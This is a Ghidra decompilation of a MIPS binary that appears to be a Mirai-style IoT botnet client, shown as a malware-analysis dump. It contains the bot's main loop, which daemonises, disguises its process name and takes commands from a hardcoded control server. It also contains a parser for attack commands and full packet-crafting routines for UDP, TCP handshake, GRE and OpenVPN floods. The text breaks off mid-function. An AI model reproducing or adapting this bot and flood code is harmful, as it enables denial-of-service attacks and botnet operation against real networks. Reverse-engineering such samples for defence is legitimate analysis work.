/*
 * Decompilato con Ghidra 11.4.3
 * Programma: S_mips
 * Architettura: MIPS:BE:32:default
 * Filtro funzioni: .*
 */

// Selezione automatica: 71 di 1013 funzioni (stringhe di rete/processi/persistenza/attacco e `main`).

// ---- release_registered_frames @ 00400718 ----

void release_registered_frames(void)

{
  btree_destroy(PTR_004a4c14 + -0x7578);
  btree_destroy(PTR_004a4c14 + -0x7584);
  PTR_004a4c14[-0x7588] = 1;
  return;
}

// ---- main @ 00400780 ----
undefined4 main(int param_1,undefined4 *param_2)

{
  undefined *puVar1;
  undefined *puVar2;
  undefined *__addr;
  undefined *puVar3;
  undefined *puVar4;
  undefined *puVar5;
  undefined4 uVar6;
  int iVar7;
  size_t sVar8;
  __pid_t _Var9;
  undefined1 uVar12;
  int *piVar10;
  ssize_t sVar11;
  uint uVar13;
  uint uVar14;
  uint uVar15;
  ushort *__buf;
  char cVar16;
  undefined4 uVar17;
  uint *puVar18;
  code *pcVar19;
  sockaddr local_610 [64];
  uint auStack_210 [32];
  uint auStack_190 [32];
  sigset_t sStack_110;
  ushort auStack_90 [16];
  socklen_t local_70;
  undefined1 local_6c;
  undefined1 local_6b;
  void *local_68;
  undefined1 local_64;
  undefined4 local_60;
  undefined4 local_58;
  undefined4 local_54;
  undefined4 local_50;
  undefined4 local_4c;
  ushort local_48 [4];
  ushort *local_40;
  uint *local_3c;
  uint *local_38;
  undefined *local_34;
  code *local_30;
  int local_2c;
  
  defend_binary();
  sigemptyset(&sStack_110);
  sigaddset(&sStack_110,2);
  sigprocmask(1,&sStack_110,(sigset_t *)0x0);
  signal(0x12,(__sighandler_t)0x1);
  signal(5,(__sighandler_t)(PTR___ehdr_start_004a4c64 + 0x5ff8));
  uVar6 = util_local_addr();
  puVar4 = PTR_LOCAL_ADDR_004a4cb0;
  puVar2 = PTR_srv_addr_004a4c88;
  *(undefined4 *)PTR_LOCAL_ADDR_004a4cb0 = uVar6;
  *(undefined4 *)puVar2 = 0x20016;
  *(undefined4 *)(puVar2 + 4) = 0x730b6f0b;
  table_init();
  puVar2 = PTR_resolve_func_004a4c6c;
  *(undefined **)PTR_resolve_func_004a4c6c = PTR___ehdr_start_004a4c64 + 0x6078;
  ensure_single_instance();
  local_40 = auStack_90;
  util_zero(local_40,0x20);
  if ((param_1 == 2) && (iVar7 = util_strlen(param_2[1]), iVar7 < 0x20)) {
    util_strcpy(local_40,param_2[1]);
    uVar17 = param_2[1];
    uVar6 = util_strlen(uVar17);
    util_zero(uVar17,uVar6);
  }
  puVar1 = PTR_LAB_004a4c50;
  util_strcpy(*param_2,PTR_LAB_004a4c50 + 0x4ee0);
  prctl(0xf,puVar1 + 0x4ee0);
  puVar1 = PTR_LAB_004a4c50;
  sVar8 = util_strlen(PTR_LAB_004a4c50 + 0x4eec);
  write(1,puVar1 + 0x4eec,sVar8);
  write(1,PTR_translit_to_tbl_2648__004a4d10 + -0x7da4,1);
  signal(0x12,(__sighandler_t)0x1);
  _Var9 = fork();
  if (0 < _Var9) {
    return 0;
  }
  puVar18 = (uint *)0x0;
  _Var9 = setsid();
  close(0);
  close(1);
  close(2);
  ioctl_keepalive();
  attack_init();
  local_34 = PTR_translit_to_tbl_2648__004a4d10 + -0x4cb0;
  local_30 = (code *)(PTR___ehdr_start_004a4c64 + 0x6018);
LAB_00400a34:
  do {
    while( true ) {
      do {
        local_3c = auStack_190;
        memset(local_3c,0,0x80);
        local_38 = auStack_210;
        memset(local_38,0,0x80);
        puVar5 = PTR_pending_connection_004a4d20;
        puVar3 = PTR_fd_ctrl_004a4ca0;
        puVar1 = PTR_fd_serv_004a4c70;
        uVar13 = *(uint *)PTR_fd_ctrl_004a4ca0;
        if (uVar13 != 0xffffffff) {
          uVar14 = uVar13 + 0x1f;
          if (-1 < (int)uVar13) {
            uVar14 = uVar13;
          }
          auStack_190[(int)uVar14 >> 5] = 1 << (uVar13 & 0x1f);
        }
        if (*(int *)PTR_fd_serv_004a4c70 == -1) {
          iVar7 = socket(2,2,0);
          *(int *)puVar1 = iVar7;
          if (iVar7 != -1) {
            local_2c = iVar7;
            uVar13 = fcntl64(iVar7,3,0);
            fcntl64(local_2c,4,uVar13 | 0x80);
            (**(code **)puVar2)();
            __addr = PTR_srv_addr_004a4c88;
            iVar7 = *(int *)puVar1;
            *puVar5 = 1;
            connect(iVar7,(sockaddr *)__addr,0x10);
          }
        }
        uVar14 = *(uint *)puVar1;
        uVar13 = uVar14 + 0x1f;
        if (-1 < (int)uVar14) {
          uVar13 = uVar14;
        }
        uVar15 = 1 << (uVar14 & 0x1f);
        iVar7 = (int)uVar13 >> 5;
        if (*puVar5 == '\0') {
          auStack_190[iVar7] = auStack_190[iVar7] | uVar15;
        }
        else {
          auStack_210[iVar7] = auStack_210[iVar7] | uVar15;
        }
        uVar13 = *(uint *)puVar3;
        if ((int)uVar13 < (int)uVar14) {
          uVar13 = uVar14;
        }
        local_50 = 0;
        local_4c = 0;
        local_58 = 0;
        local_54 = 10;
        iVar7 = __select64(uVar13 + 1,local_3c,local_38,0,&local_58);
      } while (iVar7 == -1);
      if (iVar7 == 0) {
        local_610[0]._0_4_ = local_610[0]._0_4_ & 0xffff;
        iVar7 = (int)puVar18 % 6;
        puVar18 = (uint *)((int)puVar18 + 1);
        if (iVar7 == 0) {
          local_3c = puVar18;
          send(*(int *)puVar1,local_610,2,0x4000);
          puVar18 = local_3c;
        }
      }
      uVar13 = *(uint *)puVar3;
      if (uVar13 != 0xffffffff) {
        uVar14 = uVar13 + 0x1f;
        if (-1 < (int)uVar13) {
          uVar14 = uVar13;
        }
        if ((1 << (uVar13 & 0x1f) & auStack_190[(int)uVar14 >> 5]) != 0) {
          local_70 = 0x10;
          accept(uVar13,local_610,&local_70);
          huawei_kill();
          nvr_scanner_kill();
          attack_kill_all();
          kill(-_Var9,9);
          exit(0);
        }
      }
      uVar13 = *(uint *)puVar1;
      if (*puVar5 == '\0') goto LAB_00400e04;
      *puVar5 = 0;
      uVar14 = uVar13 + 0x1f;
      if (-1 < (int)uVar13) {
        uVar14 = uVar13;
      }
      pcVar19 = local_30;
      if ((1 << (uVar13 & 0x1f) & auStack_210[(int)uVar14 >> 5]) == 0) goto LAB_00400cfc;
      local_70 = 0;
      local_610[0].sa_family = 0;
      local_610[0].sa_data[0] = '\0';
      local_610[0].sa_data[1] = '\x04';
      getsockopt(uVar13,0xffff,0x1007,&local_70,(socklen_t *)local_610);
      if (local_70 == 0) break;
      close(*(int *)puVar1);
      *(undefined4 *)puVar1 = 0xffffffff;
      uVar13 = rand_next();
      sleep(uVar13 % 10 + 1);
    }
    uVar12 = util_strlen(local_40);
    local_48[0] = CONCAT11(uVar12,(undefined1)local_48[0]);
    uVar6 = util_local_addr();
    iVar7 = *(int *)puVar1;
    *(undefined4 *)puVar4 = uVar6;
    send(iVar7,local_34,4,0x4000);
    send(*(int *)puVar1,local_48,1,0x4000);
  } while (local_48[0]._0_1_ == '\0');
  uVar6 = *(undefined4 *)puVar1;
  __buf = local_40;
  pcVar19 = (code *)PTR_send_004a4d28;
  cVar16 = local_48[0]._0_1_;
  goto LAB_00400df4;
LAB_00400e04:
  if (uVar13 == 0xffffffff) goto LAB_00400a34;
  uVar14 = uVar13 + 0x1f;
  if (-1 < (int)uVar13) {
    uVar14 = uVar13;
  }
  if ((1 << (uVar13 & 0x1f) & auStack_190[(int)uVar14 >> 5]) == 0) goto LAB_00400a34;
  __buf = local_48;
  piVar10 = __errno_location();
  *piVar10 = 0;
  sVar11 = recv(*(int *)puVar1,__buf,2,0x4002);
  if (sVar11 != -1) {
    if (sVar11 == 0) goto LAB_00400e8c;
    if (local_48[0] == 0) {
      uVar6 = *(undefined4 *)puVar1;
      cVar16 = '\x02';
      pcVar19 = (code *)PTR_recv_004a4d44;
LAB_00400df4:
      (*pcVar19)(uVar6,__buf,cVar16,0x4000);
      goto LAB_00400a34;
    }
    if (0x400 < local_48[0]) {
      close(*(int *)puVar1);
      *(undefined4 *)puVar1 = 0xffffffff;
    }
    *piVar10 = 0;
    sVar11 = recv(*(int *)puVar1,local_610,(uint)local_48[0],0x4002);
    if (sVar11 != -1) {
      if (sVar11 != 0) {
        recv(*(int *)puVar1,__buf,2,0x4000);
        sVar8 = (size_t)local_48[0];
        if (1 < sVar8) {
          uVar13 = sVar8 - 2;
          sVar8 = uVar13 & 0xffff;
          local_48[0] = (ushort)uVar13;
        }
        recv(*(int *)puVar1,local_610,sVar8,0x4000);
        iVar7 = attack_parse(local_610,local_48[0],&local_70);
        if (iVar7 == 0) {
          attack_start(local_70,local_6c,local_6b,local_68,local_64,local_60);
          free(local_68);
        }
        goto LAB_00400a34;
      }
      goto LAB_00400e8c;
    }
  }
  if ((*piVar10 == 0xb) || (*piVar10 == 4)) goto LAB_00400a34;
LAB_00400e8c:
  pcVar19 = (code *)(PTR___ehdr_start_004a4c64 + 0x6018);
LAB_00400cfc:
  (*pcVar19)();
  goto LAB_00400a34;
}

// ---- deregister_tm_clones @ 00401080 ----
void deregister_tm_clones(void)

{
  return;
}

// ---- register_tm_clones @ 004010b8 ----
void register_tm_clones(void)

{
  return;
}

// ---- add_attack @ 004011b0 ----

void add_attack(undefined1 param_1,undefined4 param_2)

{
  byte bVar1;
  undefined *puVar2;
  undefined *puVar3;
  undefined4 *puVar4;
  void *pvVar5;
  
  puVar4 = (undefined4 *)calloc(1,8);
  *puVar4 = param_2;
  *(undefined1 *)(puVar4 + 1) = param_1;
  puVar3 = PTR_methods_004a4d64;
  puVar2 = PTR_methods_len_004a4d60;
  pvVar5 = realloc(*(void **)PTR_methods_004a4d64,((byte)*PTR_methods_len_004a4d60 + 1) * 4);
  bVar1 = *puVar2;
  *(void **)puVar3 = pvVar5;
  *puVar2 = bVar1 + 1;
  *(undefined4 **)((int)pvVar5 + (uint)bVar1 * 4) = puVar4;
  return;
}

// ---- attack_init @ 00401250 ----

undefined4 attack_init(void)

{
  add_attack(1,PTR_attack_udp_vse_004a4d6c);
  add_attack(4,PTR_attack_udp_plain_004a4d70);
  add_attack(9,PTR_attack_tcpstream_004a4d74);
  add_attack(2,PTR_attack_tcp_syn_004a4d78);
  add_attack(3,PTR_attack_tcp_ack_004a4d7c);
  add_attack(5,PTR_attack_udphex_004a4d80);
  add_attack(6,PTR_attack_tcpsack_004a4d84);
  add_attack(10,PTR_attack_handshake_004a4d88);
  add_attack(7,PTR_attack_udprand_004a4d8c);
  add_attack(8,PTR_attack_socket_004a4d90);
  add_attack(0xb,PTR_attack_tcppsh_004a4d94);
  add_attack(0xd,PTR_attack_wraflood_004a4d98);
  add_attack(0xc,PTR_attack_udp_custom_004a4d9c);
  add_attack(0xe,PTR_attack_gre_ip_004a4da0);
  add_attack(0xf,PTR_attack_udp_openvpn_004a4da4);
  return 1;
}

// ---- attack_kill_all @ 004013b0 ----

void attack_kill_all(void)

{
  int *piVar1;
  int *piVar2;
  
  piVar2 = (int *)(PTR_attack_ongoing_004a4da8 + 0xc);
  piVar1 = (int *)PTR_attack_ongoing_004a4da8;
  do {
    if (*piVar1 != 0) {
      kill(*piVar1,9);
    }
    *piVar1 = 0;
    piVar1 = piVar1 + 1;
  } while (piVar1 != piVar2);
  return;
}

// ---- attack_start @ 00401410 ----

void attack_start(uint param_1,uint param_2,undefined4 param_3,undefined4 param_4,undefined1 param_5
                 ,undefined4 param_6)

{
  __pid_t _Var1;
  int iVar2;
  undefined4 *puVar3;
  
  _Var1 = fork();
  *(__pid_t *)PTR_pid1_004a4dac = _Var1;
  if ((_Var1 == -1) || (0 < _Var1)) {
    return;
  }
  _Var1 = fork();
  *(__pid_t *)PTR_pid2_004a4db0 = _Var1;
  if (_Var1 != -1) {
    if (_Var1 == 0) {
      sleep(param_1);
      _Var1 = getppid();
      kill(_Var1,9);
    }
    else {
      iVar2 = 0;
      do {
        if ((int)(uint)(byte)*PTR_methods_len_004a4d60 <= iVar2) goto LAB_004014ec;
        puVar3 = *(undefined4 **)(*(int *)PTR_methods_004a4d64 + iVar2 * 4);
        iVar2 = iVar2 + 1;
      } while (*(byte *)(puVar3 + 1) != param_2);
      (*(code *)*puVar3)(param_3,param_4,param_5,param_6);
LAB_004014ec:
      sleep(5);
    }
  }
  exit(0);
}

// ---- attack_get_opt_str @ 0040155c ----

undefined4 attack_get_opt_str(uint param_1,undefined4 *param_2,uint param_3,undefined4 param_4)

{
  uint uVar1;
  
  uVar1 = 0;
  while( true ) {
    if (param_1 <= uVar1) {
      return param_4;
    }
    if (*(byte *)(param_2 + 1) == param_3) break;
    uVar1 = uVar1 + 1;
    param_2 = param_2 + 2;
  }
  return *param_2;
}

// ---- attack_get_opt_int @ 00401598 ----

undefined4 attack_get_opt_int(void)

{
  int iVar1;
  undefined4 uVar2;
  undefined4 in_a3;
  
  iVar1 = attack_get_opt_str();
  if (iVar1 != 0) {
    uVar2 = __isoc23_strtol(iVar1,0,10);
    return uVar2;
  }
  return in_a3;
}

// ---- attack_get_opt_ip @ 004015f4 ----

in_addr_t attack_get_opt_ip(void)

{
  char *__cp;
  in_addr_t iVar1;
  in_addr_t in_a3;
  
  __cp = (char *)attack_get_opt_str();
  if (__cp != (char *)0x0) {
    iVar1 = inet_addr(__cp);
    return iVar1;
  }
  return in_a3;
}

// ---- attack_parse @ 004016d4 ----

undefined4 attack_parse(undefined4 *param_1,uint param_2,undefined4 *param_3)

{
  byte bVar1;
  undefined2 *puVar2;
  void *pvVar3;
  undefined4 *puVar4;
  uint uVar5;
  undefined4 uVar6;
  undefined4 *puVar7;
  undefined1 *puVar8;
  int iVar9;
  uint uVar10;
  uint uVar11;
  undefined1 *puVar12;
  
  if (param_2 < 4) {
    return 0xffffffff;
  }
  *param_3 = *param_1;
  if (param_2 != 4) {
    *(undefined1 *)(param_3 + 1) = *(undefined1 *)(param_1 + 1);
    puVar7 = (undefined4 *)((int)param_1 + 6);
    if (param_2 != 5) {
      uVar11 = (uint)*(byte *)((int)param_1 + 5);
      param_2 = param_2 - 6;
      *(byte *)((int)param_3 + 5) = *(byte *)((int)param_1 + 5);
      if ((uVar11 != 0) && (uVar10 = uVar11 * 5, uVar10 <= param_2)) {
        puVar2 = (undefined2 *)calloc(uVar11,0x18);
        uVar5 = 0;
        param_3[2] = puVar2;
        puVar4 = puVar7;
        do {
          uVar6 = *puVar4;
          uVar5 = uVar5 + 1;
          *puVar2 = 2;
          *(undefined4 *)(puVar2 + 8) = uVar6;
          *(undefined4 *)(puVar2 + 2) = uVar6;
          *(undefined1 *)(puVar2 + 10) = *(undefined1 *)(puVar4 + 1);
          puVar2 = puVar2 + 0xc;
          puVar4 = (undefined4 *)((int)puVar4 + 5);
        } while (uVar5 < uVar11);
        if (param_2 != uVar10) {
          bVar1 = *(byte *)(uVar10 + (int)puVar7);
          *(byte *)(param_3 + 3) = bVar1;
          if (bVar1 == 0) {
            return 0;
          }
          iVar9 = param_2 + uVar11 * -5 + -1;
          puVar8 = (undefined1 *)((int)puVar7 + uVar10 + 1);
          pvVar3 = calloc((uint)bVar1,8);
          uVar11 = 0;
          param_3[4] = pvVar3;
          while( true ) {
            if (*(byte *)(param_3 + 3) <= uVar11) {
              return 0;
            }
            if (iVar9 == 0) break;
            puVar7 = (undefined4 *)(param_3[4] + uVar11 * 8);
            *(undefined1 *)(puVar7 + 1) = *puVar8;
            if (iVar9 == 1) break;
            uVar10 = (uint)(byte)puVar8[1];
            puVar12 = puVar8 + 2;
            if (iVar9 - 2U < uVar10) break;
            puVar8 = puVar12 + uVar10;
            pvVar3 = calloc(uVar10 + 1,1);
            *puVar7 = pvVar3;
            iVar9 = (iVar9 - 2U) - uVar10;
            uVar11 = uVar11 + 1;
            util_memcpy(pvVar3,puVar12,uVar10);
          }
        }
        free((void *)param_3[2]);
        free_opts(param_3[4],*(undefined1 *)(param_3 + 3));
      }
    }
  }
  return 0xffffffff;
}

// ---- attack_udp_openvpn @ 004019c8 ----

void attack_udp_openvpn(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  void *pvVar1;
  undefined2 uVar3;
  short sVar4;
  int __fd;
  uint uVar2;
  int iVar5;
  byte *pbVar6;
  size_t sVar7;
  int iVar8;
  sockaddr local_58;
  sockaddr local_48;
  sockaddr *local_38;
  sockaddr *local_34;
  int local_30;
  
  pvVar1 = calloc(param_1,4);
  uVar3 = attack_get_opt_int(param_3,param_4,7,0xffff);
  sVar4 = attack_get_opt_int(param_3,param_4,6,0xffff);
  if (sVar4 == -1) {
    sVar4 = rand_next();
  }
  local_38 = &local_48;
  pbVar6 = (byte *)(param_2 + 0x14);
  local_34 = &local_58;
  iVar8 = 0;
  while( true ) {
    if ((int)param_1 <= iVar8) {
      local_38 = (sockaddr *)PTR_openvpn_004a4dd0;
      do {
        for (sVar7 = 0; param_1 != sVar7; sVar7 = sVar7 + 1) {
          send(*(int *)((int)pvVar1 + sVar7 * 4),local_38,0x36,0x4000);
        }
      } while( true );
    }
    __fd = socket(2,1,0);
    *(int *)((int)pvVar1 + iVar8 * 4) = __fd;
    if (__fd == -1) break;
    local_48.sa_family = 2;
    local_48.sa_data[2] = '\0';
    local_48.sa_data[3] = '\0';
    local_48.sa_data[4] = '\0';
    local_48.sa_data[5] = '\0';
    local_48.sa_data._0_2_ = sVar4;
    bind(__fd,local_38,0x10);
    iVar5 = *(int *)(pbVar6 + -4);
    local_58.sa_family = 2;
    local_58.sa_data._0_2_ = uVar3;
    if (*pbVar6 < 0x20) {
      local_30 = iVar5;
      uVar2 = rand_next();
      iVar5 = local_30 + (uVar2 >> (*pbVar6 & 0x1f));
    }
    iVar8 = iVar8 + 1;
    pbVar6 = pbVar6 + 0x18;
    local_58.sa_data._2_4_ = iVar5;
    connect(__fd,local_34,0x10);
  }
  exit(1);
}

// ---- attack_handshake @ 00401ba4 ----

void attack_handshake(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  sockaddr *__addr;
  undefined *puVar1;
  uint uVar2;
  uint uVar3;
  uint uVar4;
  char cVar12;
  uint uVar5;
  int iVar6;
  int __fd;
  int iVar7;
  int *piVar8;
  undefined1 *puVar9;
  undefined4 uVar10;
  undefined2 uVar11;
  undefined1 *unaff_s3;
  int iVar13;
  int iVar14;
  code *pcVar15;
  void *__buf;
  undefined8 uVar16;
  undefined8 uVar17;
  undefined1 auStack_1a8 [20];
  ushort local_194;
  uint local_188;
  sockaddr sStack_a8;
  sockaddr local_98;
  socklen_t local_88;
  int local_84;
  void *local_80;
  void *local_7c;
  uint local_78;
  uint local_74;
  uint local_70;
  uint local_6c;
  uint local_68;
  uint local_64;
  uint local_60;
  undefined4 local_5c;
  undefined4 local_58;
  uint local_54;
  uint local_50;
  int local_4c;
  sockaddr *local_48;
  sockaddr *local_44;
  socklen_t *local_40;
  undefined1 *local_3c;
  size_t local_38;
  uint local_34;
  int local_30;
  
  local_80 = calloc(param_1,0x10);
  local_7c = calloc(param_1,4);
  uVar2 = attack_get_opt_int(param_3,param_4,2,0);
  uVar3 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar4 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar12 = attack_get_opt_int(param_3,param_4,5,1);
  uVar5 = attack_get_opt_int(param_3,param_4,7,0xffff);
  local_70 = attack_get_opt_int(param_3,param_4,0xb,0);
  local_6c = attack_get_opt_int(param_3,param_4,0xc,1);
  local_68 = attack_get_opt_int(param_3,param_4,0xd,1);
  local_64 = attack_get_opt_int(param_3,param_4,0xe,0);
  local_60 = attack_get_opt_int(param_3,param_4,0xf,0);
  local_5c = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar6 = attack_get_opt_int(param_3,param_4,0,0x300);
  local_58 = attack_get_opt_int(param_3,param_4,1,1);
  __fd = socket(2,3,6);
  if (__fd == -1) {
    do {
      sleep(1);
    } while( true );
  }
  local_84 = 1;
  iVar7 = setsockopt(__fd,0,3,&local_84,4);
  pcVar15 = (code *)PTR_close_004a4c74;
  if (iVar7 == -1) {
    do {
      (*pcVar15)(__fd);
      __fd = 1;
      pcVar15 = (code *)PTR_sleep_004a4c78;
    } while( true );
  }
  local_48 = &local_98;
  local_54 = uVar2 & 0xff;
  local_44 = &sStack_a8;
  local_78 = uVar3 & 0xffff;
  local_50 = uVar4 & 0xff;
  local_40 = &local_88;
  local_4c = (int)cVar12;
  local_74 = uVar5 & 0xffff;
  local_3c = auStack_1a8;
  local_84 = 0;
  do {
    if ((int)param_1 <= local_84) {
      cVar12 = (char)local_58;
      do {
        for (local_84 = 0; local_84 < (int)param_1; local_84 = local_84 + 1) {
          __buf = *(void **)((int)local_7c + local_84 * 4);
          if (local_78 == 0xffff) {
            uVar11 = rand_next();
            *(undefined2 *)((int)__buf + 4) = uVar11;
          }
          if (cVar12 != '\0') {
            rand_str((int)__buf + 0x28,iVar6);
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar11 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 10) = uVar11;
          *(undefined2 *)((int)__buf + 0x24) = 0;
          uVar2 = *(uint *)((int)local_80 + local_84 * 0x10 + 4);
          *(uint *)((int)local_80 + local_84 * 0x10 + 4) = uVar2 + 1;
          *(uint *)((int)__buf + 0x18) = uVar2 & 0xffff;
          *(uint *)((int)__buf + 0x1c) = (uint)*(ushort *)((int)local_80 + local_84 * 0x10 + 10);
          uVar11 = checksum_tcpudp(__buf,(int)__buf + 0x14,iVar6 + 0x14U & 0xffff,iVar6 + 0x14U);
          *(undefined2 *)((int)__buf + 0x24) = uVar11;
          __addr = (sockaddr *)(param_2 + local_84 * 0x18);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          sendto(__fd,__buf,iVar6 + 0x28,0x4000,__addr,0x10);
        }
      } while( true );
    }
LAB_00401ed4:
    iVar7 = socket(2,2,0);
    if (iVar7 != -1) {
      uVar2 = fcntl64(iVar7,3,0);
      fcntl64(iVar7,4,uVar2 | 0x80);
      local_98.sa_family = 2;
      iVar14 = param_2 + local_84 * 0x18;
      iVar13 = *(int *)(iVar14 + 0x10);
      if (*(byte *)(iVar14 + 0x14) < 0x20) {
        uVar2 = rand_next();
        iVar13 = iVar13 + (uVar2 >> (*(byte *)(param_2 + local_84 * 0x18 + 0x14) & 0x1f));
      }
      uVar2 = local_74;
      local_98.sa_data._2_4_ = iVar13;
      if (local_74 == 0xffff) {
        uVar2 = rand_next();
        uVar2 = uVar2 & 0xffff;
      }
      local_98.sa_data._0_2_ = SUB42(uVar2,0);
      connect(iVar7,local_48,0x10);
      uVar16 = __time64(0);
      do {
        local_88 = 0x10;
        uVar2 = recvfrom(__fd,local_3c,0x100,0x4000,local_44,local_40);
        if (uVar2 == 0xffffffff) {
          return;
        }
        if (((sStack_a8.sa_data._2_4_ == local_98.sa_data._2_4_) && (0x28 < uVar2)) &&
           ((uint)local_194 == (uint)(ushort)local_98.sa_data._0_2_)) {
          if ((local_188 & 0x120000) == 0x120000) {
            iVar14 = *(int *)(unaff_s3 + 4);
            iVar13 = *(int *)(unaff_s3 + 8);
            uVar11 = *(undefined2 *)(unaff_s3 + 2);
            iVar7 = local_84 * 4;
            piVar8 = (int *)((int)local_80 + local_84 * 0x10);
            local_38 = iVar6 + 0x28;
            local_30._0_1_ = local_98.sa_data[2];
            local_30._1_1_ = local_98.sa_data[3];
            local_30._2_1_ = local_98.sa_data[4];
            local_30._3_1_ = local_98.sa_data[5];
            *piVar8 = local_98.sa_data._2_4_;
            *(undefined2 *)((int)piVar8 + 0xe) = local_98.sa_data._0_2_;
            piVar8[1] = iVar14;
            piVar8[2] = iVar13;
            *(undefined2 *)(piVar8 + 3) = uVar11;
            local_34 = (uint)(ushort)local_98.sa_data._0_2_;
            puVar9 = (undefined1 *)malloc(local_38);
            unaff_s3 = puVar9 + 0x14;
            *(short *)(puVar9 + 2) = (short)local_38;
            *puVar9 = 0x45;
            *(undefined1 **)((int)local_7c + iVar7) = puVar9;
            puVar9[1] = (char)local_54;
            *(short *)(puVar9 + 4) = (short)local_78;
            puVar9[8] = (char)local_50;
            if (local_4c != 0) {
              *(undefined2 *)(puVar9 + 6) = 0x4000;
            }
            *(short *)(puVar9 + 0x16) = (short)local_34;
            puVar9[9] = 6;
            puVar1 = PTR_LOCAL_ADDR_004a4cb0;
            *(int *)(puVar9 + 0x10) = local_30;
            *(undefined2 *)(puVar9 + 0x14) = uVar11;
            *(int *)(puVar9 + 0x18) = iVar13;
            uVar10 = *(undefined4 *)puVar1;
            *(int *)(puVar9 + 0x1c) = iVar14;
            *(undefined4 *)(puVar9 + 0xc) = uVar10;
            *(ushort *)(puVar9 + 0x20) = *(ushort *)(puVar9 + 0x20) & 0xfee | 0x8011;
            uVar11 = rand_next();
            *(undefined2 *)(puVar9 + 0x22) = uVar11;
            puVar9[0x21] = (byte)((local_6c & 1) << 4) | (byte)((local_70 & 1) << 5) |
                           (byte)((local_68 & 1) << 3) | (byte)((local_64 & 1) << 2) |
                           (byte)((local_60 & 1) << 1) | (byte)local_5c & 1 | puVar9[0x21] & 0xc0;
            rand_str(puVar9 + 0x28,iVar6);
            break;
          }
          if ((local_188 & 0x50000) != 0) goto LAB_00401ec4;
        }
        uVar17 = __time64(0);
        uVar4 = (uint)uVar17 - (int)uVar16;
        uVar2 = (int)((ulonglong)uVar17 >> 0x20) - (int)((ulonglong)uVar16 >> 0x20);
        uVar3 = (uint)((uint)uVar17 < uVar4);
        if ((0 < (int)(uVar2 - uVar3)) || ((uVar2 == uVar3 && (10 < uVar4)))) goto LAB_00401ec4;
      } while( true );
    }
    local_84 = local_84 + 1;
  } while( true );
LAB_00401ec4:
  close(iVar7);
  goto LAB_00401ed4;
}

// ---- attack_gre_ip @ 00402364 ----

void attack_gre_ip(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  char cVar1;
  undefined1 uVar10;
  ushort uVar7;
  undefined1 uVar11;
  char cVar12;
  uint uVar2;
  int __fd;
  int iVar3;
  uint uVar4;
  undefined4 uVar5;
  short sVar8;
  undefined2 uVar9;
  sockaddr *__addr;
  undefined1 *puVar6;
  void *__buf;
  int local_58 [2];
  int local_50;
  void *local_4c;
  uint local_48;
  uint local_44;
  undefined4 local_40;
  undefined4 local_3c;
  int local_38;
  uint local_34;
  int local_30;
  undefined1 *local_2c;
  
  local_4c = calloc(param_1,4);
  uVar10 = attack_get_opt_int(param_3,param_4,2,0);
  uVar7 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar11 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar12 = attack_get_opt_int(param_3,param_4,5,1);
  local_48 = attack_get_opt_int(param_3,param_4,6,0xffff);
  local_44 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar2 = attack_get_opt_int(param_3,param_4,0,0x200);
  local_40 = attack_get_opt_int(param_3,param_4,1,1);
  local_3c = attack_get_opt_int(param_3,param_4,0x13,0);
  local_50 = attack_get_opt_int(param_3,param_4,0x19,*(undefined4 *)PTR_LOCAL_ADDR_004a4cb0);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_58[0] = 1;
    iVar3 = setsockopt(__fd,0,3,local_58,4);
    if (iVar3 != -1) {
      local_48 = local_48 & 0xffff;
      cVar1 = (char)local_3c;
      local_58[0] = 0;
      local_44 = local_44 & 0xffff;
      uVar4 = uVar2 & 0xffff;
      local_3c = uVar4 + 0x34;
      local_38 = uVar4 + 0x1c;
      local_30 = uVar4 + 8;
      local_34 = ~(uint)uVar7;
      while (local_58[0] < (int)param_1) {
        local_2c = (undefined1 *)local_58[0];
        puVar6 = (undefined1 *)calloc(0x5e6,4);
        puVar6[1] = uVar10;
        *(ushort *)(puVar6 + 4) = uVar7;
        puVar6[8] = uVar11;
        *(undefined1 **)((int)local_4c + (int)local_2c * 4) = puVar6;
        *puVar6 = 0x45;
        *(short *)(puVar6 + 2) = (short)local_3c;
        if (cVar12 != '\0') {
          *(undefined2 *)(puVar6 + 6) = 0x4000;
        }
        puVar6[0x19] = uVar10;
        puVar6[0x20] = uVar11;
        puVar6[9] = 0x2f;
        *(int *)(puVar6 + 0xc) = local_50;
        *(undefined4 *)(puVar6 + 0x10) = *(undefined4 *)((int)local_2c * 0x18 + param_2 + 0x10);
        *(undefined2 *)(puVar6 + 0x16) = 0x800;
        puVar6[0x18] = 0x45;
        *(short *)(puVar6 + 0x1a) = (short)local_38;
        *(short *)(puVar6 + 0x1c) = (short)local_34;
        if (cVar12 != '\0') {
          *(undefined2 *)(puVar6 + 0x1e) = 0x4000;
        }
        puVar6[0x21] = 0x11;
        local_2c = puVar6;
        iVar3 = rand_next();
        *(int *)(local_2c + 0x24) = iVar3;
        if (cVar1 == '\0') {
          iVar3 = 0x3ff - iVar3;
        }
        else {
          iVar3 = *(int *)(local_2c + 0x10);
        }
        *(int *)(local_2c + 0x28) = iVar3;
        *(short *)(local_2c + 0x2c) = (short)local_48;
        local_58[0] = local_58[0] + 1;
        *(short *)(local_2c + 0x2e) = (short)local_44;
        *(short *)(local_2c + 0x30) = (short)local_30;
      }
      cVar12 = (char)local_40;
      local_3c = uVar2 + 0x34;
      local_40 = uVar2 + 8;
      do {
        for (local_58[0] = 0; local_58[0] < (int)param_1; local_58[0] = local_58[0] + 1) {
          __buf = *(void **)((int)local_4c + local_58[0] * 4);
          local_38 = (int)__buf + 0x2c;
          iVar3 = local_58[0] * 0x18 + param_2;
          if (*(byte *)(iVar3 + 0x14) < 0x20) {
            local_38 = *(int *)(iVar3 + 0x10);
            uVar4 = rand_next();
            *(uint *)((int)__buf + 0x10) =
                 (uVar4 >> (*(byte *)(local_58[0] * 0x18 + param_2 + 0x14) & 0x1f)) + local_38;
          }
          if (local_50 == -1) {
            uVar5 = rand_next();
